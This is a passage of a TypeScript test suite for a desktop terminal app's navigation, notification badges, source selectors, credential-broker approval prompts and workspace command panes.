    work.querySelector<HTMLButtonElement>('.chappa-work-row[data-key="ABC-1"] .chappa-work-pr')!.click();
    expect(work.classList.contains("active")).toBe(false);
    const prs = page(root, "prs")!;
    expect(prs.classList.contains("active")).toBe(true);
    expect(prs.querySelector<HTMLElement>(".chappa-pr-row.focused")?.dataset.id).toBe("github/owner/repo/#1");
    expect(prs.querySelector(".chappa-sv-tab.active")?.getAttribute("data-tab")).toBe("mine");
    // One level back per arrow: PRs → Work → Needs you → the workspace.
    expect(arrow(prs).getAttribute("aria-label")).toBe("Back to Work");
    arrow(prs).click();
    expect(work.classList.contains("active")).toBe(true);
    expect(arrow(work).getAttribute("aria-label")).toBe("Back to Needs you");
    key(work, { key: "Escape" });
    // Escape first closed the open detail; the next one steps back.
    expect(work.classList.contains("active")).toBe(true);
    key(work, { key: "Escape" });
    expect(needs.classList.contains("active")).toBe(true);
    expect(arrow(needs).getAttribute("aria-label")).toBe("Back to the workspace");
    arrow(needs).click();
    expect(needs.classList.contains("active")).toBe(false);
    panelDispose(app);
    root.remove();
  });

  it("a Needs you PR row opens the PRs view at the PR; the stacks' red components are not Needs you rows", async () => {
    const { root, app } = await mountedWithSources(
      { sources: [sourceRow("fx", ALL), sourceRow("two", ["environment"])], hiddenViews: [] },
      { ...fixtureAnswers(), "fx/environment": sourceFixture("environment"), "two/environment": sourceFixture("environment") },
    );
    entry(root, "attention").click();
    const needs = page(root, "attention")!;
    needs.querySelector<HTMLButtonElement>('.chappa-needs-row[data-id="pr:github/owner/repo/#7"] .chappa-sv-title')!.click();
    const prs = page(root, "prs")!;
    expect(prs.classList.contains("active")).toBe(true);
    expect(prs.querySelector(".chappa-sv-tab.active")?.getAttribute("data-tab")).toBe("reviewing");
    expect(prs.querySelector<HTMLElement>(".chappa-pr-row.focused")?.dataset.id).toBe("github/owner/repo/#7");
    prs.querySelector<HTMLButtonElement>(":scope > .chappa-sv-header > .chappa-back-arrow")!.click();
    expect(needs.classList.contains("active")).toBe(true);
    // Both stacks have broken components; they stay in Environment.
    expect(needs.querySelectorAll('.chappa-needs-row[data-id^="env:"]').length).toBe(0);
    expect(needs.querySelector('[data-section="environment"]')).toBeNull();
    panelDispose(app);
    root.remove();
  });

  it("every page reached by drilling in starts its header with the back arrow, which names where it returns", async () => {
    const { root, app } = await mountedWithSources({ sources: [sourceRow("fx", ALL)], hiddenViews: [] });
    await app.newShell();
    await FLUSH();
    const leadsWithArrow = (header: Element | null | undefined): string => {
      const first = header?.firstElementChild;
      expect(first?.classList.contains("chappa-back-arrow")).toBe(true);
      expect(first?.textContent).toBe("←");
      // The way back is the arrow alone: no other back, close or × control.
      const others = [...(header?.querySelectorAll("button") ?? [])].filter((b) => b !== first).map((b) => b.textContent ?? "");
      expect(others.filter((t) => /^(×|✕|Close|Back)/.test(t.trim()))).toEqual([]);
      return first!.getAttribute("aria-label") ?? "";
    };
    for (const view of ALL) {
      entry(root, view).click();
      const p = page(root, view)!;
      expect(leadsWithArrow(p.querySelector(":scope > .chappa-sv-header"))).toMatch(/^Back to “.+”$/);
      entry(root, "projects").click();
    }
    root.querySelector<HTMLButtonElement>(".chappa-dashboard-open")!.click();
    expect(leadsWithArrow(root.querySelector(".chappa-dashboard .chappa-dash-header"))).toMatch(/^Back to “.+”$/);
    root.querySelector<HTMLButtonElement>(".chappa-dashboard-open")!.click();
    app.openSettings();
    expect(leadsWithArrow(document.querySelector(".chappa-settings-title-row"))).toBe("Back to the workspace");
    panelDispose(app);
    root.remove();
  });

  it("terminal attention is a Needs you row; a bell is listed but not counted, a waiting agent counts; a click selects the terminal", async () => {
    const { root, app } = await mountedWithSources({ sources: [], hiddenViews: [] });
    await app.newShell();
    await app.newShell();
    await app.newShell();
    await FLUSH();
    const [first, second] = [...vd(app).entries.keys()];
    const map = vd(app).entries;
    map.set(first, railReducer(map.get(first)!, { type: "status", status: "running", exitCode: null }));
    map.set(first, railReducer(map.get(first)!, { type: "bell" }));
    vd(app).renderRail();
    // A bell alone puts no number on the rail.
    expect(badge(root)).toBe("");
    map.set(second, railReducer(map.get(second)!, { type: "status", status: "running", exitCode: null }));
    map.set(second, railReducer(map.get(second)!, { type: "attention", attention: "agent-waiting" }));
    vd(app).renderRail();
    expect(badge(root)).toBe("1");
    entry(root, "attention").click();
    const rows = [...page(root, "attention")!.querySelectorAll<HTMLElement>(".chappa-needs-row")];
    expect(rows.map((r) => r.dataset.id)).toEqual([`term:term:${second}`, `term:term:${first}`]);
    expect(rows[1].querySelector(".chappa-needs-badge")?.textContent).toBe("needs attention");
    rows[1].querySelector<HTMLButtonElement>(".chappa-sv-title")!.click();
    expect(vd(app).activeId).toBe(first);
    expect(page(root, "attention")?.classList.contains("active")).toBe(false);
    // The waiting agent still counts.
    expect(badge(root)).toBe("1");
    panelDispose(app);
    root.remove();
  });

  it("the PRs entry counts the PRs that need you; team-only and optional reviews never do", async () => {
    const answers = fixtureAnswers();
    const { root, app, sources } = await mountedWithSources({ sources: [sourceRow("fx", ALL)], hiddenViews: [] }, answers);
    const prsBadge = (): string => entry(root, "prs").querySelector(".chappa-nav-badge")?.textContent ?? "";
    // #1-#3 mine (action, draft, ready), #6 replied, #7 required vote.
    expect(prsBadge()).toBe("5");
    expect(entry(root, "prs").title).toBe("PRs from fx: 5 need you (Ctrl+Shift+3)");
    const prs = sourceFixture("prs");
    // #7 becomes optional, #10 (team-only) moves to the vote bucket: neither counts.
    prs.items[6] = { ...prs.items[6], me: { required: false, vote: "none" } };
    prs.items[9] = { ...prs.items[9], bucket: "vote" };
    answers["fx/prs"] = prs;
    sources.emit({ event: "view", source_id: "fx", view: "prs" });
    await FLUSH();
    await FLUSH();
    expect(prsBadge()).toBe("4");
    expect(badge(root)).toBe("9");
    // Nothing left that needs you: no number, a plain title.
    answers["fx/prs"] = { ...prs, items: prs.items.filter((p) => p.role === "reviewing" && p.bucket !== "replied") };
    sources.emit({ event: "view", source_id: "fx", view: "prs" });
    await FLUSH();
    await FLUSH();
    expect(prsBadge()).toBe("");
    expect(entry(root, "prs").title).toBe("PRs from fx (Ctrl+Shift+3)");
    panelDispose(app);
    root.remove();
  });

  it("a source awaiting review shows a hint at the foot of the activity bar that opens Settings ▸ Sources; it goes once answered, and a down source adds none", async () => {
    const pending = sourceRow("raw", ["prs"], { trusted: false, status: "needs_review" });
    const { root, app, sources } = await mountedWithSources({ sources: [sourceRow("fx", ALL), pending], hiddenViews: [] });
    const hint = (): HTMLButtonElement | null => root.querySelector<HTMLButtonElement>(".chappa-activity-bar .chappa-views-hint:not([hidden])");
    expect(hint()?.textContent).toBe("1 source to review");
    // The hint sits in the bar's foot, above Settings.
    expect(hint()?.nextElementSibling?.classList.contains("chappa-rail-gear")).toBe(true);
    hint()!.click();
    expect(app.settingsPaneElement?.style.display).toBe("flex");
    expect(app.settingsPaneElement?.querySelector('.chappa-settings-tab[data-tab="sources"]')?.getAttribute("aria-selected")).toBe("true");
    sources.setListing({ sources: [sourceRow("fx", ALL), pending, sourceRow("raw2", ["work"], { trusted: false, status: "needs_review" })], hiddenViews: [] });
    sources.emit({ event: "sources" });
    await FLUSH();
    expect(hint()?.textContent).toBe("2 sources to review");
    // Answered (trusted) and one down: no hint.
    sources.setListing({ sources: [sourceRow("fx", ALL, { status: "down" }), sourceRow("raw", ["prs"])], hiddenViews: [] });
    sources.emit({ event: "sources" });
    await FLUSH();
    expect(hint()).toBeNull();
    expect(entries(root)).toEqual(BAR);
    panelDispose(app);
    root.remove();
  });

  it("source news: the first poll is silent; a new item notifies once, leading with its name; the center entry opens Needs you", async () => {
    const answers = fixtureAnswers();
    const { root, app, api, sources } = await mountedWithSources({ sources: [sourceRow("fx", ALL)], hiddenViews: [] }, answers);
    const center = vd(app).center;
    expect(center.entries.length).toBe(0);
    const att = sourceFixture("attention");
    att.items.push({ id: "deploy-9", title: "[Deploy 9](https://registry.example/d/9) failed", detail: "on web", group: "Deploys" });
    answers["fx/attention"] = att;
    vd(app).windowFocused = false;
    sources.emit({ event: "view", source_id: "fx", view: "attention" });
    await FLUSH();
    await FLUSH();
    expect(center.entries.map((e) => [e.title, e.body, e.processName, e.view])).toEqual([["Deploy 9 failed", "on web", "fx", "attention"]]);
    expect((api.osNotify as ReturnType<typeof vi.fn>).mock.calls).toEqual([["Deploy 9 failed", "on web"]]);
    // The same poll again is not news.
    sources.emit({ event: "view", source_id: "fx", view: "attention" });
    await FLUSH();
    await FLUSH();
    expect(center.entries.length).toBe(1);
    expect(badge(root)).toBe("11");
    vd(app).focusCenterEntry(center.entries[0]);
    expect(page(root, "attention")?.classList.contains("active")).toBe(true);
    panelDispose(app);
    root.remove();
  });

  it("news from a view switched off moves the baseline but says nothing", async () => {
    const answers = fixtureAnswers();
    const { app, root, sources } = await mountedWithSources({ sources: [sourceRow("fx", ALL)], hiddenViews: ["prs"] }, answers);
    const prs = sourceFixture("prs");
    prs.items[3] = { ...prs.items[3], bucket: "ready" };
    answers["fx/prs"] = prs;
    sources.emit({ event: "view", source_id: "fx", view: "prs" });
    await FLUSH();
    await FLUSH();
    expect(vd(app).center.entries.length).toBe(0);
    panelDispose(app);
    root.remove();
  });

  it("the Environment entry shows a dot, red for a broken component, amber for a warning, never a count", async () => {
    const answers: Record<string, unknown> = { ...fixtureAnswers(), "fx/environment": sourceFixture("environment") };
    const { root, app, sources } = await mountedWithSources({ sources: [sourceRow("fx", ALL)], hiddenViews: [] }, answers);
    const dot = (): string | undefined => entry(root, "environment").querySelector<HTMLElement>(".chappa-nav-dot")?.dataset.level;
    expect(entries(root)).toEqual(BAR);
    expect(dot()).toBe("bad");
    expect(entry(root, "environment").querySelector(".chappa-nav-badge")?.textContent).toBe("");
    expect(entry(root, "environment").title).toBe("Environment from fx: something is broken (Ctrl+Shift+4)");
    // The four red components are the dot's, not Needs you's count.
    expect(badge(root)).toBe("10");
    const env = sourceFixture("environment");
    answers["fx/environment"] = { ...env, components: [{ id: "api", group: "app", state: "starting" }], alerts: [{ text: "Disk is 85 percent full", severity: "warn" }] };
    sources.emit({ event: "view", source_id: "fx", view: "environment" });
    await FLUSH();
    await FLUSH();
    expect(dot()).toBe("warn");
    expect(badge(root)).toBe("10");
    answers["fx/environment"] = { ...env, components: [{ id: "api", group: "app", state: "up" }], alerts: [] };
    sources.emit({ event: "view", source_id: "fx", view: "environment" });
    await FLUSH();
    await FLUSH();
    expect(dot()).toBeUndefined();
    expect(entry(root, "environment").title).toBe("Environment from fx (Ctrl+Shift+4)");
    panelDispose(app);
    root.remove();
  });

  it("Needs you lists only what waits on the person: no stack rows, its sections each say when nothing waits", async () => {
    const answers: Record<string, unknown> = { ...fixtureAnswers(), "fx/environment": sourceFixture("environment") };
    const { root, app } = await mountedWithSources({ sources: [sourceRow("fx", ALL)], hiddenViews: [] }, answers);
    entry(root, "attention").click();
    const needs = page(root, "attention")!;
    const ids = [...needs.querySelectorAll<HTMLElement>(".chappa-needs-section")].map((s) => s.dataset.section);
    expect(ids).toEqual(["work", "terminals", "prs", "group:Builds", "group:Incidents"]);
    expect(needs.querySelector('[data-section="terminals"] .chappa-dt-empty')?.textContent).toBe("No terminal or agent is waiting for you.");
    expect(needs.querySelectorAll('.chappa-needs-row[data-id^="env:"]').length).toBe(0);
    panelDispose(app);
    root.remove();
  });

  it("Ctrl+Shift+1…5 select the tabs in bar order, from anywhere in the window; plain Ctrl+digit does not", async () => {
    const { root, app } = await mountedWithSources({ sources: [sourceRow("fx", ALL)], hiddenViews: [] });
    await app.newShell();
    await FLUSH();
    const shellId = vd(app).activeId;
    const press = (digit: number): void => {
      window.dispatchEvent(new KeyboardEvent("keydown", { key: "!", code: `Digit${digit}`, ctrlKey: true, shiftKey: true, bubbles: true, cancelable: true }));
    };
    window.dispatchEvent(new KeyboardEvent("keydown", { key: "2", code: "Digit2", ctrlKey: true, bubbles: true, cancelable: true }));
    expect(page(root, "attention")?.classList.contains("active") ?? false).toBe(false);
    press(2);
    expect(page(root, "attention")?.classList.contains("active")).toBe(true);
    expect(entry(root, "attention").classList.contains("selected")).toBe(true);
    press(4);
    expect(page(root, "environment")?.classList.contains("active")).toBe(true);
    expect(page(root, "attention")?.classList.contains("active")).toBe(false);
    press(1);
    expect(page(root, "work")?.classList.contains("active")).toBe(true);
    press(5);
    expect(page(root, "work")?.classList.contains("active")).toBe(false);
    expect(entry(root, "projects").classList.contains("selected")).toBe(true);
    expect(vd(app).activeId).toBe(shellId);
    panelDispose(app);
    root.remove();
  });

  it("each tab keeps its place: a view drilled into comes back as it was after Projects; only its arrow steps up", async () => {
    const { root, app } = await mountedWithSources({ sources: [sourceRow("fx", ALL)], hiddenViews: [] });
    await app.newShell();
    await FLUSH();
    const shellId = vd(app).activeId;
    const arrow = (p: HTMLElement) => p.querySelector<HTMLButtonElement>(":scope > .chappa-sv-header > .chappa-back-arrow")!;
    entry(root, "attention").click();
    page(root, "attention")!.querySelector<HTMLButtonElement>('.chappa-needs-row[data-id="att:fx|review-note-1"] .chappa-sv-title')!.click();
    const work = page(root, "work")!;
    expect(work.classList.contains("active")).toBe(true);
    expect(work.querySelector(".chappa-work-detail-title")?.textContent).toBe("ABC-2 Rename the web build step");
    // Projects shows the shell; nothing is unwound.
    entry(root, "projects").click();
    expect(work.classList.contains("active")).toBe(false);
    expect(vd(app).activeId).toBe(shellId);
    expect(root.querySelector<HTMLElement>(".chappa-rail")!.hidden).toBe(false);
    // Work comes back on its item, still drilled in from Needs you.
    entry(root, "work").click();
    expect(work.classList.contains("active")).toBe(true);
    expect(work.querySelector(".chappa-work-detail-title")?.textContent).toBe("ABC-2 Rename the web build step");
    expect(arrow(work).getAttribute("aria-label")).toBe("Back to Needs you");
    // Another tab and back: the same.
    entry(root, "prs").click();
    entry(root, "work").click();
    expect(work.querySelector(".chappa-work-detail-title")?.textContent).toBe("ABC-2 Rename the web build step");
    expect(arrow(work).getAttribute("aria-label")).toBe("Back to Needs you");
    // The arrow steps up one level.
    arrow(work).click();
    const needs = page(root, "attention")!;
    expect(needs.classList.contains("active")).toBe(true);
    // Needs you itself returns to the shell the Projects tab showed.
    expect(arrow(needs).getAttribute("aria-label")).toMatch(/^Back to “.+”$/);
    // Work's place was spent by its arrow: its tab opens at the top.
    entry(root, "work").click();
    expect(arrow(work).getAttribute("aria-label")).not.toBe("Back to Needs you");
    panelDispose(app);
    root.remove();
  });

  it("a page drilled into inside a view survives switching tabs, and falls back to the view's top once what it shows is gone", async () => {
    const answers: Record<string, unknown> = { ...fixtureAnswers(), "fx/environment": sourceFixture("environment") };
    const { root, app, sources } = await mountedWithSources({ sources: [sourceRow("fx", ALL)], hiddenViews: [] }, answers);
    entry(root, "environment").click();
    const env = page(root, "environment")!;
    env.querySelector<HTMLButtonElement>('.chappa-env-row[data-key="fx|api"] .chappa-env-name')!.click();
    expect(env.querySelector<HTMLElement>(".chappa-env-page")?.dataset.key).toBe("fx|api");
    entry(root, "prs").click();
    entry(root, "environment").click();
    expect(env.querySelector<HTMLElement>(".chappa-env-page")?.dataset.key).toBe("fx|api");
    entry(root, "projects").click();
    entry(root, "environment").click();
    expect(env.querySelector<HTMLElement>(".chappa-env-page")?.dataset.key).toBe("fx|api");
    // Away again; the component stops being reported meanwhile.
    entry(root, "projects").click();
    const gone = sourceFixture("environment") as unknown as Record<string, unknown> & { components: Record<string, unknown>[] };
    answers["fx/environment"] = { ...gone, components: gone.components.filter((c) => c.id !== "api") };
    sources.emit({ event: "view", source_id: "fx", view: "environment" });
    await FLUSH();
    await FLUSH();
    entry(root, "environment").click();
    expect(env.querySelector(".chappa-env-page")).toBeNull();
    expect(env.classList.contains("covered")).toBe(false);
    panelDispose(app);
    root.remove();
  });

  it("with no trusted source, a view's empty state links to Settings ▸ Sources, which leaves by its back arrow", async () => {
    const { root, app } = await mountedWithSources({ sources: [], hiddenViews: [] });
    for (const view of ["work", "prs", "environment"]) {
      entry(root, view).click();
      const link = page(root, view)!.querySelector<HTMLButtonElement>(".chappa-sv-empty .chappa-sv-empty-link");
      expect(link?.textContent, view).toBe("Open Settings ▸ Sources");
    }
    page(root, "environment")!.querySelector<HTMLButtonElement>(".chappa-sv-empty-link")!.click();
    expect(app.settingsPaneElement?.style.display).toBe("flex");
    expect(app.settingsPaneElement?.querySelector('.chappa-settings-tab[data-tab="sources"]')?.getAttribute("aria-selected")).toBe("true");
    const back = app.settingsPaneElement!.querySelector<HTMLElement>(".chappa-settings-title-row")?.firstElementChild as HTMLButtonElement;
    expect(back.classList.contains("chappa-back-arrow")).toBe(true);
    back.click();
    expect(app.settingsPaneElement?.style.display).toBe("none");
    expect(page(root, "environment")?.classList.contains("active")).toBe(true);
    panelDispose(app);
    root.remove();
    const served = await mountedWithSources({ sources: [sourceRow("fx", ALL)], hiddenViews: [] });
    // Served, the link goes.
    entry(served.root, "work").click();
    expect(served.root.querySelector(".chappa-sv-empty-link")).toBeNull();
    panelDispose(served.app);
    served.root.remove();
  });


  it("the selected tab is remembered and comes back on the next start", async () => {
    const first = await mountedWithSources({ sources: [sourceRow("fx", ALL)], hiddenViews: [] });
    entry(first.root, "prs").click();
    expect(readNavTab()).toBe("prs");
    panelDispose(first.app);
    first.root.remove();
    const second = await mountedWithSources({ sources: [sourceRow("fx", ALL)], hiddenViews: [] });
    expect(page(second.root, "prs")?.classList.contains("active")).toBe(true);
    expect(entry(second.root, "prs").classList.contains("selected")).toBe(true);
    expect(second.root.querySelector<HTMLElement>(".chappa-rail")!.hidden).toBe(true);
    // Back on Projects: that is what the next start shows.
    entry(second.root, "projects").click();
    expect(readNavTab()).toBe("projects");
    panelDispose(second.app);
    second.root.remove();
  });

  it("with several sources each view has a selector: PRs narrows to the picked one, remembered; one source shows none", async () => {
    const two = { freshness: { asOf: "2026-01-15T10:00:00Z" }, items: [prItem("#99", { repo: "other/repo" })] };
    const { root, app } = await mountedWithSources(
      { sources: [sourceRow("fx", ALL), sourceRow("two", ["prs"])], hiddenViews: [] },
      { ...fixtureAnswers(), "two/prs": two },
    );
    entry(root, "prs").click();
    const prs = page(root, "prs")!;
    const picks = (): string[] => [...prs.querySelectorAll<HTMLButtonElement>(".chappa-source-pick")].map((b) => b.textContent ?? "");
    const rowIds = (): string[] => [...prs.querySelectorAll<HTMLElement>(".chappa-pr-row")].map((r) => r.dataset.id!);
    expect(prs.querySelector<HTMLElement>(".chappa-source-picker")?.hidden).toBe(false);
    expect(picks()).toEqual(["All", "fx", "two"]);
    expect(rowIds()).toContain("github/other/repo/#99");
    expect(rowIds()).toContain("github/owner/repo/#1");
    prs.querySelector<HTMLButtonElement>('.chappa-source-pick[data-source="two"]')!.click();
    expect(rowIds()).toEqual(["github/other/repo/#99"]);
    expect(readViewSource("prs")).toBe("two");
    // The tab's count still covers every source.
    expect(entry(root, "prs").querySelector(".chappa-nav-badge")?.textContent).toBe("6");
    prs.querySelector<HTMLButtonElement>('.chappa-source-pick[data-source="*"]')!.click();
    expect(rowIds()).toContain("github/owner/repo/#1");
    expect(readViewSource("prs")).toBeNull();
    // Work has one source: no selector.
    entry(root, "work").click();
    expect(page(root, "work")?.querySelector<HTMLElement>(".chappa-source-picker")?.hidden).toBe(true);
    panelDispose(app);
    root.remove();
  });

  it("a selector lists only the sources with rows in its view; one that empties drops out and the pick falls back to All", async () => {
    const answers: Record<string, unknown> = {
      ...fixtureAnswers(),
      "two/prs": { freshness: { asOf: "2026-01-15T10:00:00Z" }, items: [] },
      "three/prs": { freshness: { asOf: "2026-01-15T10:00:00Z" }, items: [prItem("#98", { repo: "third/repo" })] },
    };
    const { root, app, sources } = await mountedWithSources(
      { sources: [sourceRow("fx", ALL), sourceRow("two", ["prs"]), sourceRow("three", ["prs"])], hiddenViews: [] },
      answers,
    );
    entry(root, "prs").click();
    const prs = page(root, "prs")!;
    const picks = (): string[] => [...prs.querySelectorAll<HTMLButtonElement>(".chappa-source-pick")].map((b) => b.textContent ?? "");
    // `two` serves PRs but has none: it is no choice.
    expect(picks()).toEqual(["All", "fx", "three"]);
    prs.querySelector<HTMLButtonElement>('.chappa-source-pick[data-source="three"]')!.click();
    expect(readViewSource("prs")).toBe("three");
    answers["three/prs"] = { freshness: { asOf: "2026-01-15T10:05:00Z" }, items: [] };
    sources.emit({ event: "view", source_id: "three", view: "prs" });
    await FLUSH();
    await FLUSH();
    // With one source left that has rows, the selector hides; the page shows them all.
    expect(prs.querySelector<HTMLElement>(".chappa-source-picker")?.hidden).toBe(true);
    expect([...prs.querySelectorAll<HTMLElement>(".chappa-pr-row")].map((r) => r.dataset.id)).toContain("github/owner/repo/#1");
    panelDispose(app);
    root.remove();
  });

  it("Environment shows one stack at a time, the first by default, with a selector to switch", async () => {
    const { root, app } = await mountedWithSources(
      { sources: [sourceRow("fx", ALL), sourceRow("two", ["environment"])], hiddenViews: [] },
      { ...fixtureAnswers(), "fx/environment": sourceFixture("environment"), "two/environment": sourceFixture("environment") },
    );
    entry(root, "environment").click();
    const env = page(root, "environment")!;
    const blocks = (): string[] => [...env.querySelectorAll<HTMLElement>(".chappa-env-block")].map((b) => b.dataset.source!);
    const picks = (): string[] => [...env.querySelectorAll<HTMLButtonElement>(".chappa-source-pick")].map((b) => b.textContent ?? "");
    expect(picks()).toEqual(["fx", "two"]);
    expect(env.querySelector(".chappa-source-picker-label")?.textContent).toBe("Stack");
    expect(blocks()).toEqual(["fx"]);
    env.querySelector<HTMLButtonElement>('.chappa-source-pick[data-source="two"]')!.click();
    expect(blocks()).toEqual(["two"]);
    expect(readViewSource("environment")).toBe("two");
    // The dot still reads every stack.
    expect(entry(root, "environment").querySelector<HTMLElement>(".chappa-nav-dot")?.dataset.level).toBe("bad");
    panelDispose(app);
    root.remove();
  });

  it("a Needs you source selector narrows the page to that source's rows and leaves the terminals to All; the badge keeps counting everything", async () => {
    const { root, app } = await mountedWithSources(
      { sources: [sourceRow("fx", ALL), sourceRow("two", ["attention"])], hiddenViews: [] },
      { ...fixtureAnswers(), "two/attention": { freshness: { asOf: "2026-01-15T10:00:00Z" }, items: [{ id: "nightly", title: "Nightly failed", detail: "", group: "Builds" }] } },
    );
    entry(root, "attention").click();
    const needs = page(root, "attention")!;
    const ids = (): string[] => [...needs.querySelectorAll<HTMLElement>(".chappa-needs-row")].map((r) => r.dataset.id!);
    expect(ids()).toContain("att:two|nightly");
    expect(ids()).toContain("att:fx|review-note-1");
    const total = badge(root);
    needs.querySelector<HTMLButtonElement>('.chappa-source-pick[data-source="two"]')!.click();
    expect(ids()).toEqual(["att:two|nightly"]);
    expect(badge(root)).toBe(total);
    panelDispose(app);
    root.remove();
  });

  it("environment news: a component turning red notifies once, titled with its name; the entry opens the Environment view", async () => {
    const answers: Record<string, unknown> = { ...fixtureAnswers(), "fx/environment": sourceFixture("environment") };
    const { root, app, api, sources } = await mountedWithSources({ sources: [sourceRow("fx", ALL)], hiddenViews: [] }, answers);
    const center = vd(app).center;
    expect(center.entries.length).toBe(0);
    const env = sourceFixture("environment") as unknown as Record<string, unknown> & { components: Record<string, unknown>[] };
    const mailer = env.components.findIndex((c) => c.id === "mailer");
    env.components[mailer] = { ...env.components[mailer], state: "crashloop", hint: "Restarting" };
    answers["fx/environment"] = env;
    vd(app).windowFocused = false;
    sources.emit({ event: "view", source_id: "fx", view: "environment" });
    await FLUSH();
    await FLUSH();
    expect(center.entries.map((e) => [e.title, e.body, e.processName, e.view])).toEqual([["Mailer", "crash loop: Restarting", "fx", "environment"]]);
    expect((api.osNotify as ReturnType<typeof vi.fn>).mock.calls).toEqual([["Mailer", "crash loop: Restarting"]]);
    // A recovery says nothing.
    answers["fx/environment"] = sourceFixture("environment");
    sources.emit({ event: "view", source_id: "fx", view: "environment" });
    await FLUSH();
    await FLUSH();
    expect(center.entries.length).toBe(1);
    vd(app).focusCenterEntry(center.entries[0]);
    expect(page(root, "environment")?.classList.contains("active")).toBe(true);
    panelDispose(app);
    root.remove();
  });
});

// --- credential broker asks ------------------------------------------

describe("credential broker asks", () => {
  it("a waiting broker call is announced with what it is and never opens its approval window by itself", async () => {
    const { api, notified } = stubApi();
    const broker = new FakeBroker(fakeState(), []);
    const asks = new BrokerAsks(broker, () => true);
    const root = document.createElement("div");
    document.body.appendChild(root);
    const app = new App({ root, api, confirm: async () => false, brokerAsks: asks });
    await app.mount();
    const d = drive(app);

    // Window not focused: an OS notification naming the call, no window.
    d.windowFocused = false;
    broker.pendingValue = [fakeAsk()];
    await asks.start();
    expect(notified).toEqual([
      ["Waiting for your approval: Merge pull request #12", "forge: PUT /repos/shop/pulls/12/merge"],
    ]);
    expect(document.querySelector("[data-role=brokerAsk]")).toBeNull();

    // Window focused: a banner instead, and still no window.
    d.windowFocused = true;
    broker.pendingValue = [fakeAsk(), fakeAsk({ id: "ask-2", say: "Delete branch old", exact: { argv: ["forge", "branch", "delete", "old"] } })];
    broker.emitPendingChanged();
    await FLUSH();
    expect(notified).toHaveLength(1);
    const banner = root.querySelector<HTMLElement>(".chappa-banner")!;
    expect(banner.querySelector(".chappa-banner-title")!.textContent).toBe("Waiting for your approval: Delete branch old");
    expect(document.querySelector("[data-role=brokerAsk]")).toBeNull();

    // The person clicks the banner: now the approval window opens, for that call.
    banner.click();
    await FLUSH();
    const box = document.querySelector<HTMLElement>("[data-role=brokerAsk]")!;
    expect(box).not.toBeNull();
    expect(box.querySelector("[data-role=brokerSay]")!.textContent).toContain("Delete branch old");
    box.querySelector<HTMLButtonElement>("[data-role=brokerLater]")!.click();
    await FLUSH();
    panelDispose(app);
    root.remove();
  });

  it("a waiting broker call is a Needs you row read by its sentence, counted, opening its window on a click and gone once decided", async () => {
    const { api } = stubApi();
    const broker = new FakeBroker(fakeState(), []);
    const asks = new BrokerAsks(broker, () => true);
    const root = document.createElement("div");
    document.body.appendChild(root);
    const app = new App({ root, api, confirm: async () => false, brokerAsks: asks });
    await app.mount();
    const tab = root.querySelector<HTMLButtonElement>('.chappa-activity-bar .chappa-nav-tab[data-tab="attention"]')!;
    const badge = (): string => tab.querySelector(".chappa-nav-badge")?.textContent ?? "";
    expect(badge()).toBe("");
    broker.pendingValue = [
      fakeAsk({
        id: "ask-9",
        say: "Open a pull request in owner/repo from the branch fix\u202e",
        actor: { kind: "agent", label: "agent 4 (pi)", project: "shop" },
        exact: { argv: ["gh", "pr", "create", "--repo", "owner/repo", "--head", "fix"] },
        ageSecs: 125,
      }),
    ];
    await asks.start();
    await FLUSH();
    expect(badge()).toBe("1");
    // Nothing opened by itself.
    expect(document.querySelector("[data-role=brokerAsk]")).toBeNull();
    tab.click();
    const needs = root.querySelector<HTMLElement>('.chappa-stack > .chappa-source-view[data-view="attention"]')!;
    const row = needs.querySelector<HTMLElement>('.chappa-needs-row[data-id="broker:ask-9"]')!;
    expect(row).not.toBeNull();
    const title = row.querySelector<HTMLElement>(".chappa-sv-title")!.textContent!;
    // The sentence, its invisible character shown; never the raw command.
    expect(title).toBe("Open a pull request in owner/repo from the branch fix\\u{202e}");
    expect(row.textContent).not.toContain("pr create");
    expect(row.querySelector(".chappa-sv-detail")!.textContent).toBe("agent 4 (pi) · project shop · through forge · waiting 2 min");
    // A click opens that call's approval window, as its notification does.
    row.querySelector<HTMLButtonElement>(".chappa-sv-title")!.click();
    await FLUSH();
    const box = document.querySelector<HTMLElement>("[data-role=brokerAsk]")!;
    expect(box).not.toBeNull();
    expect(box.querySelector("[data-role=brokerSay]")!.textContent).toContain("Open a pull request in owner/repo");
    box.querySelector<HTMLButtonElement>("[data-role=brokerLater]")!.click();
    await FLUSH();
    // Decided elsewhere (or expired): the row and the count go.
    broker.pendingValue = [];
    broker.emitPendingChanged();
    await FLUSH();
    expect(needs.querySelector('.chappa-needs-row[data-id="broker:ask-9"]')).toBeNull();
    expect(badge()).toBe("");
    panelDispose(app);
    root.remove();
  });
});

// --- a command's pane is its card: never a TERMINALS row, and exactly the
// card whose pane is on screen reads selected -------------------------

describe("App command panes and the selected card", () => {
  type Driver = {
    applyCreated: (p: ipc.TerminalCreatedEvent) => void;
    dropEntry: (id: number, closeViaPanel?: boolean) => void;
    entries: Map<number, RailEntry>;
    activate: (id: number) => void;
    cycle: (dir: 1 | -1) => void;
  };
  const drive = (app: App): Driver => app as unknown as Driver;
  const terminalRows = (root: HTMLElement): number =>
    root.querySelectorAll(".chappa-rail-list .chappa-rail-item").length;
  const wsCard = (root: HTMLElement, name: string): HTMLElement =>
    [...root.querySelectorAll<HTMLElement>(".chappa-workspace-cmd-list .chappa-process-row")].find(
      (el) => el.querySelector(".chappa-process-name")?.textContent === name,
    )!;
  const selectedWsCards = (root: HTMLElement): string[] =>
    [...root.querySelectorAll<HTMLElement>(".chappa-workspace-cmd-list .chappa-process-row.active")].map(
      (el) => el.querySelector(".chappa-process-name")?.textContent ?? "",
    );
  const ids: Record<string, number> = { alpha: 42, beta: 43, gamma: 44 };

  /** Three workspace commands: alpha and beta auto-start (ids 42, 43),
   *  gamma stays stopped. */
  async function threeCommands(): Promise<{ api: TerminalApi; root: HTMLElement; app: App }> {
    const { api } = stubApi();
    vi.mocked(api.listWorkspaceCommands).mockResolvedValue([
      wsCmdDto("alpha", "node alpha.mjs", { autoStart: true }),
      wsCmdDto("beta", "node beta.mjs", { autoStart: true }),
      wsCmdDto("gamma", "node gamma.mjs"),
    ]);
    vi.mocked(api.startWorkspaceCommand).mockImplementation(async (name: string) => ids[name]);
    const root = document.createElement("div");
    document.body.appendChild(root);
    const app = new App({ root, api, confirm: async () => false });
    await app.mount();
    await FLUSH();
    return { api, root, app };
  }

  it("a running workspace command shows as its card only, never as a TERMINALS row", async () => {
    const { root, app } = await threeCommands();
    expect(drive(app).entries.get(42)?.kind).toBe("workspace-command");
    expect(drive(app).entries.get(43)?.kind).toBe("workspace-command");
